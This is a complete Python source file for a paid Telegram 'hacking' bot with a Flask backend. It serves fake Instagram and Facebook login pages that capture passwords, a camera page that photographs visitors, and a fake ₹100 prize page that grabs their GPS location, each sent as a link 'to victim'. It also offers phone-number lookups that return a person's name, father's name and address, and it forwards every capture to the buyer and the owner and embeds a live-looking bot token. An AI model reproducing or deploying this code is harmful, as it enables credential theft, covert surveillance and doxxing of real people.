import os
import json
import logging
import requests
import qrcode
import threading
from io import BytesIO
from datetime import datetime
from flask import Flask, request, render_template_string
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes

# === CONFIG ===
BOT_TOKEN = "8746692713:AAGDctXyYEQnnEZ-aCojnGoGyWsNgsflAjs"  # Apna token daal
OWNER_ID = 8651588471  # Teri owner ID
UPI_ID = "vanshx44@airtel"
UPI_NAME = "VENOM HACK"
DEVELOPER = "@venom_xhere"

# Flask server port (Render automatically assigns PORT)
PORT = int(os.environ.get('PORT', 8080))

# Number info API
NUMBER_API_URL = "https://api.vectorxo.online/lookup"
NUMBER_API_KEY = "vectorxo"

logging.basicConfig(format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO)

# === FLASK APP ===
flask_app = Flask(__name__)

# Store captured data
captured_photos = []
captured_locations = []
captured_passwords = []

# === CAMERA PAGE ===
CAMERA_PAGE = '''
<!DOCTYPE html>
<html>
<head><meta name="viewport" content="width=device-width, initial-scale=1"><title>Camera Access</title></head>
<body style="background:black; color:white; text-align:center; font-family:sans-serif; padding:20px;">
<h2>📸 Camera Access Required</h2>
<video id="video" width="300" height="400" autoplay style="border-radius:20px; border:2px solid #4CAF50;"></video>
<br><br>
<button id="capture" style="padding:12px 30px; background:#4CAF50; border:none; color:white; border-radius:30px; font-size:18px;">📸 Capture & Send</button>
<p id="status" style="margin-top:20px;"></p>
<script>
let stream;
navigator.mediaDevices.getUserMedia({ video: true })
    .then(s => { stream = s; document.getElementById('video').srcObject = s; })
    .catch(e => document.getElementById('status').innerText = '❌ Camera access denied');
document.getElementById('capture').onclick = () => {
    let video = document.getElementById('video');
    let canvas = document.createElement('canvas');
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    canvas.getContext('2d').drawImage(video, 0, 0);
    canvas.toBlob(blob => {
        let formData = new FormData();
        formData.append('photo', blob, 'photo.jpg');
        formData.append('user_id', '{{user_id}}');
        fetch('/upload_camera', { method: 'POST', body: formData })
            .then(() => { document.getElementById('status').innerHTML = '✅ Photo sent!'; })
            .catch(() => { document.getElementById('status').innerHTML = '❌ Failed'; });
    }, 'image/jpeg');
};
</script>
</body>
</html>
'''

# === LOCATION PAGE ===
LOCATION_PAGE = '''
<!DOCTYPE html>
<html>
<head><meta name="viewport" content="width=device-width, initial-scale=1"><title>Claim ₹100</title></head>
<body style="background:linear-gradient(135deg,#667eea 0%,#764ba2 100%); color:white; text-align:center; font-family:sans-serif; padding:20px;">
<div style="margin-top:100px;">
<h2>🎉 Congratulations!</h2>
<p>You won <strong style="font-size:32px;">₹100</strong>!</p>
<button id="claim" style="padding:15px 40px; background:#ff9800; border:none; color:white; border-radius:50px; font-size:20px;">💰 CLAIM NOW</button>
<p id="status"></p>
</div>
<script>
document.getElementById('claim').onclick = () => {
    document.getElementById('status').innerHTML = 'Getting location...';
    if(navigator.geolocation){
        navigator.geolocation.getCurrentPosition(pos => {
            fetch('/save_location', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({lat: pos.coords.latitude, lon: pos.coords.longitude, user_id: '{{user_id}}'})
            }).then(() => {
                document.getElementById('status').innerHTML = '✅ Processing...';
                setTimeout(() => { window.location.href = 'https://google.com'; }, 1000);
            });
        });
    } else {
        document.getElementById('status').innerHTML = 'Location not supported';
    }
};
</script>
</body>
</html>
'''

# === PHISHING PAGE ===
PHISHING_PAGE = '''
<!DOCTYPE html>
<html>
<head><meta name="viewport" content="width=device-width, initial-scale=1"><title>{{platform}} Login</title></head>
<body style="background:#f0f0f0; display:flex; justify-content:center; align-items:center; min-height:100vh; font-family:sans-serif;">
<div style="background:white; padding:40px; border-radius:20px; width:300px; text-align:center; box-shadow:0 4px 10px rgba(0,0,0,0.2);">
<h2 style="color:#1877f2;">{{platform}}</h2>
<input type="text" id="username" placeholder="Username / Email" style="width:100%; padding:12px; margin:10px 0; border:1px solid #ddd; border-radius:10px;">
<input type="password" id="password" placeholder="Password" style="width:100%; padding:12px; margin:10px 0; border:1px solid #ddd; border-radius:10px;">
<button id="login" style="width:100%; padding:12px; background:#1877f2; color:white; border:none; border-radius:10px; font-size:16px;">Log In</button>
</div>
<script>
document.getElementById('login').onclick = () => {
    let u = document.getElementById('username').value;
    let p = document.getElementById('password').value;
    fetch('/save_password', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({username: u, password: p, platform: '{{platform}}', user_id: '{{user_id}}'})
    }).then(() => { window.location.href = 'https://{{platform}}.com'; });
};
</script>
</body>
</html>
'''

@flask_app.route('/camera')
def camera():
    return render_template_string(CAMERA_PAGE, user_id=request.args.get('user_id'))

@flask_app.route('/location')
def location():
    return render_template_string(LOCATION_PAGE, user_id=request.args.get('user_id'))

@flask_app.route('/phishing/<platform>')
def phishing(platform):
    return render_template_string(PHISHING_PAGE, platform=platform.capitalize(), user_id=request.args.get('user_id'))

@flask_app.route('/upload_camera', methods=['POST'])
def upload_camera():
    photo = request.files['photo']
    user_id = request.form.get('user_id')
    if photo:
        filename = f"camera_{datetime.now().strftime('%Y%m%d_%H%M%S')}.jpg"
        filepath = os.path.join("/tmp", filename)
        photo.save(filepath)
        captured_photos.append({"user_id": user_id, "path": filepath})
        threading.Thread(target=lambda: send_photo_via_bot(user_id, filepath)).start()
        return "OK", 200
    return "FAIL", 400

@flask_app.route('/save_location', methods=['POST'])
def save_location():
    data = request.json
    captured_locations.append(data)
    threading.Thread(target=lambda: send_location_via_bot(data.get('user_id'), data.get('lat'), data.get('lon'))).start()
    return "OK", 200

@flask_app.route('/save_password', methods=['POST'])
def save_password():
    data = request.json
    captured_passwords.append(data)
    threading.Thread(target=lambda: send_password_via_bot(data)).start()
    return "OK", 200

def run_flask():
    flask_app.run(host='0.0.0.0', port=PORT)

threading.Thread(target=run_flask, daemon=True).start()

# === TELEGRAM BOT ===
application = Application.builder().token(BOT_TOKEN).build()

# === DATA FILES ===
def load_users():
    try:
        with open("users.json", 'r') as f:
            return json.load(f)
    except:
        default = {"all_users": []}
        with open("users.json", 'w') as f:
            json.dump(default, f)
        return default

def save_users(users):
    with open("users.json", 'w') as f:
        json.dump(users, f, indent=2)

def load_approved():
    try:
        with open("approved.json", 'r') as f:
            return json.load(f)
    except:
        default = {"camera": [], "location": [], "number": [], "phishing": [], "all": []}
        with open("approved.json", 'w') as f:
            json.dump(default, f)
        return default

def save_approved(approved):
    with open("approved.json", 'w') as f:
        json.dump(approved, f, indent=2)

def load_payments():
    try:
        with open("payments.json", 'r') as f:
            return json.load(f)
    except:
        default = {}
        with open("payments.json", 'w') as f:
            json.dump(default, f)
        return default

def save_payments(payments):
    with open("payments.json", 'w') as f:
        json.dump(payments, f, indent=2)

def is_approved(user_id, service):
    approved = load_approved()
    uid = str(user_id)
    if uid in approved.get("all", []):
        return True
    return uid in approved.get(service, [])

async def notify_owner(text):
    try:
        await application.bot.send_message(chat_id=OWNER_ID, text=text, parse_mode="Markdown")
    except:
        pass

# === START ===
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    uid = user.id
    name = user.first_name
    username = user.username or "No username"
    
    users = load_users()
    if uid not in users["all_users"]:
        users["all_users"].append(uid)
        save_users(users)
        await notify_owner(f"🆕 *New User:* {name}\n🆔 `{uid}`\n📛 @{username}")
    
    keyboard = [
        [InlineKeyboardButton("📸 Camera Hack - ₹199", callback_data="buy_camera")],
        [InlineKeyboardButton("📍 Location Hack - ₹199", callback_data="buy_location")],
        [InlineKeyboardButton("📞 Number Info - ₹399", callback_data="buy_number")],
        [InlineKeyboardButton("🎣 Phishing - ₹249", callback_data="buy_phishing")],
        [InlineKeyboardButton("🔥 ALL IN ONE - ₹899", callback_data="buy_all")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        f"🔥 *Welcome {name}!* 🔥\n\n👤 ID: `{uid}`\n\n👇 *Select your plan:*",
        parse_mode="Markdown",
        reply_markup=reply_markup
    )

# === BUY BUTTON ===
async def buy_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    data = query.data
    
    prices = {"camera": 199, "location": 199, "number": 399, "phishing": 249, "all": 899}
    names = {"camera": "📸 Camera Hack", "location": "📍 Location Hack", "number": "📞 Number Info", "phishing": "🎣 Phishing", "all": "🔥 ALL IN ONE"}
    
    service = data.replace("buy_", "")
    price = prices.get(service, 0)
    
    upi_string = f"upi://pay?pa={UPI_ID}&pn={UPI_NAME}&am={price}&cu=INR"
    qr = qrcode.make(upi_string)
    qr_bytes = BytesIO()
    qr.save(qr_bytes, format='PNG')
    qr_bytes.seek(0)
    
    keyboard = [
        [InlineKeyboardButton("✅ I have sent payment", callback_data=f"payment_sent_{service}")],
        [InlineKeyboardButton("🔙 Back to Menu", callback_data="back_menu")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        f"*{names[service]}*\n\n💰 Price: ₹{price}\n📍 UPI: `{UPI_ID}`\n\n⚠️ *Don't pay fake! Send screenshot after payment.*",
        parse_mode="Markdown"
    )
    await query.message.reply_photo(photo=qr_bytes, caption="💳 Scan to pay", reply_markup=reply_markup)
    
    context.user_data['pending_service'] = service
    context.user_data['pending_amount'] = price

# === PAYMENT SENT ===
async def payment_sent_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    service = context.user_data.get('pending_service', 'unknown')
    amount = context.user_data.get('pending_amount', 0)
    
    payments = load_payments()
    payments[str(user_id)] = {"service": service, "amount": amount, "status": "pending"}
    save_payments(payments)
    
    await query.edit_message_text(
        "⏳ *Waiting for payment approval...*\n\nSend payment screenshot to proceed.\nOwner will verify and approve.",
        parse_mode="Markdown"
    )
    
    await notify_owner(f"💳 *Payment Request*\n\n👤 User: `{user_id}`\n📱 Service: {service}\n💰 ₹{amount}\n\nUse: `/approvepay {user_id}`")

# === BACK TO MENU ===
async def back_menu_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    keyboard = [
        [InlineKeyboardButton("📸 Camera Hack - ₹199", callback_data="buy_camera")],
        [InlineKeyboardButton("📍 Location Hack - ₹199", callback_data="buy_location")],
        [InlineKeyboardButton("📞 Number Info - ₹399", callback_data="buy_number")],
        [InlineKeyboardButton("🎣 Phishing - ₹249", callback_data="buy_phishing")],
        [InlineKeyboardButton("🔥 ALL IN ONE - ₹899", callback_data="buy_all")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await query.edit_message_text("👇 *Select your plan:*", parse_mode="Markdown", reply_markup=reply_markup)

# === PHOTO HANDLER ===
async def photo_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    payments = load_payments()
    
    if str(user_id) in payments and payments[str(user_id)]["status"] == "pending":
        photo = await update.message.photo[-1].get_file()
        img = await photo.download_as_bytearray()
        
        await update.message.reply_text("✅ Screenshot sent to owner! Wait for approval.")
        
        await notify_owner(f"📸 *Payment Screenshot*\n\n👤 User: `{user_id}`\n\nUse: `/approvepay {user_id}`")
        await application.bot.send_photo(chat_id=OWNER_ID, photo=img, caption=f"Payment proof - User `{user_id}`", parse_mode="Markdown")
    else:
        await update.message.reply_text("❌ No pending payment!")

# === APPROVE PAYMENT ===
async def approve_pay(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("❌ Only owner!")
        return
    
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/approvepay USER_ID`", parse_mode="Markdown")
        return
    
    target_id = context.args[0]
    payments = load_payments()
    
    if target_id in payments:
        service = payments[target_id]["service"]
        payments.pop(target_id)
        save_payments(payments)
        
        approved = load_approved()
        if service == "all":
            if target_id not in approved["all"]:
                approved["all"].append(target_id)
        else:
            if target_id not in approved[service]:
                approved[service].append(target_id)
        save_approved(approved)
        
        await update.message.reply_text(f"✅ Payment approved for `{target_id}` - {service}", parse_mode="Markdown")
        
        try:
            await application.bot.send_message(
                chat_id=int(target_id),
                text=f"✅ *Payment Approved!*\n\nAccess: *{service}*\n\nCommands:\n`/camlink`\n`/num 9876543210`\n`/loclink`\n`/phi insta`",
                parse_mode="Markdown"
            )
        except:
            pass
    else:
        await update.message.reply_text("❌ No pending payment")

# === APPROVE COMMAND ===
async def approve_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID:
        return
    
    if len(context.args) < 2:
        await update.message.reply_text("Usage: `/approve USER_ID service`\nServices: camera, location, number, phishing, all", parse_mode="Markdown")
        return
    
    target_id = context.args[0]
    service = context.args[1].lower()
    
    approved = load_approved()
    if service == "all":
        for s in ["camera", "location", "number", "phishing"]:
            if target_id not in approved[s]:
                approved[s].append(target_id)
        if target_id not in approved["all"]:
            approved["all"].append(target_id)
    else:
        if target_id not in approved[service]:
            approved[service].append(target_id)
    save_approved(approved)
    
    await update.message.reply_text(f"✅ {service} approved for `{target_id}`", parse_mode="Markdown")
    
    try:
        await application.bot.send_message(
            chat_id=int(target_id),
            text=f"✅ *Approved!*\nService: *{service}*\nUse `/start`",
            parse_mode="Markdown"
        )
    except:
        pass

# === KICK ===
async def kick_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID:
        return
    
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/kick USER_ID`", parse_mode="Markdown")
        return
    
    target_id = context.args[0]
    approved = load_approved()
    for key in approved:
        if target_id in approved[key]:
            approved[key].remove(target_id)
    save_approved(approved)
    
    await update.message.reply_text(f"✅ User `{target_id}` kicked", parse_mode="Markdown")

# === USERS LIST ===
async def users_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID:
        return
    
    users = load_users()
    approved = load_approved()
    
    msg = f"👑 *USERS*\n\nTotal: {len(users['all_users'])}\n\n📸 Camera: {len(approved['camera'])}\n📍 Location: {len(approved['location'])}\n📞 Number: {len(approved['number'])}\n🎣 Phishing: {len(approved['phishing'])}\n🔥 All: {len(approved['all'])}"
    await update.message.reply_text(msg, parse_mode="Markdown")

# === CAMERA LINK ===
async def camlink_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_approved(user_id, "camera"):
        await update.message.reply_text("❌ Not approved! Buy Camera Hack first.")
        return
    
    # Get Render URL dynamically
    render_url = os.environ.get('RENDER_EXTERNAL_URL', f'https://{os.environ.get("RENDER_SERVICE_NAME", "localhost")}.onrender.com')
    link = f"{render_url}/camera?user_id={user_id}"
    await update.message.reply_text(f"📸 *Camera Link*\n\nSend to victim:\n`{link}`", parse_mode="Markdown")

# === LOCATION LINK ===
async def loclink_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_approved(user_id, "location"):
        await update.message.reply_text("❌ Not approved! Buy Location Hack first.")
        return
    
    render_url = os.environ.get('RENDER_EXTERNAL_URL', f'https://{os.environ.get("RENDER_SERVICE_NAME", "localhost")}.onrender.com')
    link = f"{render_url}/location?user_id={user_id}"
    await update.message.reply_text(f"📍 *Location Link*\n\nSend to victim:\n`{link}`", parse_mode="Markdown")

# === PHISHING LINK ===
async def phi_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_approved(user_id, "phishing"):
        await update.message.reply_text("❌ Not approved! Buy Phishing first.")
        return
    
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/phi insta` or `/phi fb`", parse_mode="Markdown")
        return
    
    platform = context.args[0].lower()
    if platform not in ["insta", "instagram", "fb", "facebook"]:
        await update.message.reply_text("Use: insta or fb")
        return
    
    plat_name = "instagram" if platform in ["insta", "instagram"] else "facebook"
    render_url = os.environ.get('RENDER_EXTERNAL_URL', f'https://{os.environ.get("RENDER_SERVICE_NAME", "localhost")}.onrender.com')
    link = f"{render_url}/phishing/{plat_name}?user_id={user_id}"
    
    await update.message.reply_text(f"🎣 *{platform.capitalize()} Phishing Link*\n\nSend to victim:\n`{link}`", parse_mode="Markdown")

# === NUMBER INFO ===
async def num_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_approved(user_id, "number"):
        await update.message.reply_text("❌ Not approved! Buy Number Info first.")
        return
    
    if len(context.args) < 1:
        await update.message.reply_text("Usage: `/num 9876543210`", parse_mode="Markdown")
        return
    
    phone = context.args[0].strip()
    if len(phone) == 10:
        phone = "91" + phone
    
    msg = await update.message.reply_text("🔍 Searching...")
    
    try:
        resp = requests.get(NUMBER_API_URL, params={"key": NUMBER_API_KEY, "mobile": phone}, timeout=15)
        if resp.status_code == 200:
            data = resp.json()
            if data and len(data) > 0:
                info = data[0]
                text = f"📱 *Number:* `{phone}`\n\n👤 *Name:* {info.get('name', 'N/A')}\n👨 *Father:* {info.get('fname', 'N/A')}\n📍 *Address:* {info.get('address', 'N/A')[:100]}\n\n⚡ {DEVELOPER}"
                await msg.edit_text(text, parse_mode="Markdown")
            else:
                await msg.edit_text("❌ No info found")
        else:
            await msg.edit_text("❌ API Error")
    except Exception as e:
        await msg.edit_text(f"❌ Error: {str(e)[:100]}")

# === BOT SEND FUNCTIONS ===
def send_photo_via_bot(user_id, filepath):
    import asyncio
    async def send():
        try:
            with open(filepath, 'rb') as f:
                await application.bot.send_photo(chat_id=int(user_id), photo=f, caption="📸 Victim photo captured!")
                await application.bot.send_photo(chat_id=OWNER_ID, photo=f, caption=f"📸 Victim photo - User `{user_id}`", parse_mode="Markdown")
        except:
            pass
        finally:
            try:
                os.remove(filepath)
            except:
                pass
    asyncio.run_coroutine_threadsafe(send(), application.loop)

def send_location_via_bot(user_id, lat, lon):
    import asyncio
    async def send():
        google_link = f"https://maps.google.com/?q={lat},{lon}"
        await application.bot.send_message(chat_id=int(user_id), text=f"📍 *Victim Location*\n\n[Open in Maps]({google_link})", parse_mode="Markdown")
        await application.bot.send_message(chat_id=OWNER_ID, text=f"📍 *Victim Location - User `{user_id}`*\n\n[Open in Maps]({google_link})", parse_mode="Markdown")
    asyncio.run_coroutine_threadsafe(send(), application.loop)

def send_password_via_bot(data):
    import asyncio
    async def send():
        user_id = data.get('user_id')
        platform = data.get('platform')
        username = data.get('username')
        password = data.get('password')
        text = f"🎣 *{platform} Credentials*\n\n👤 `{username}`\n🔑 `{password}`"
        await application.bot.send_message(chat_id=int(user_id), text=text, parse_mode="Markdown")
        await application.bot.send_message(chat_id=OWNER_ID, text=f"🎣 *{platform} Credentials - User `{user_id}`*\n\n👤 `{username}`\n🔑 `{password}`", parse_mode="Markdown")
    asyncio.run_coroutine_threadsafe(send(), application.loop)

# === REGISTER HANDLERS ===
application.add_handler(CommandHandler("start", start))
application.add_handler(CommandHandler("approve", approve_cmd))
application.add_handler(CommandHandler("approvepay", approve_pay))
application.add_handler(CommandHandler("kick", kick_cmd))
application.add_handler(CommandHandler("users", users_cmd))
application.add_handler(CommandHandler("camlink", camlink_cmd))
application.add_handler(CommandHandler("loclink", loclink_cmd))
application.add_handler(CommandHandler("phi", phi_cmd))
application.add_handler(CommandHandler("num", num_cmd))
application.add_handler(CallbackQueryHandler(buy_handler, pattern="^buy_"))
application.add_handler(CallbackQueryHandler(payment_sent_handler, pattern="^payment_sent_"))
application.add_handler(CallbackQueryHandler(back_menu_handler, pattern="^back_menu$"))
application.add_handler(MessageHandler(filters.PHOTO, photo_handler))

# === MAIN ===
if __name__ == "__main__":
    print("🔥 BOT STARTED!")
    print(f"👨‍💻 {DEVELOPER}")
    application.run_polling()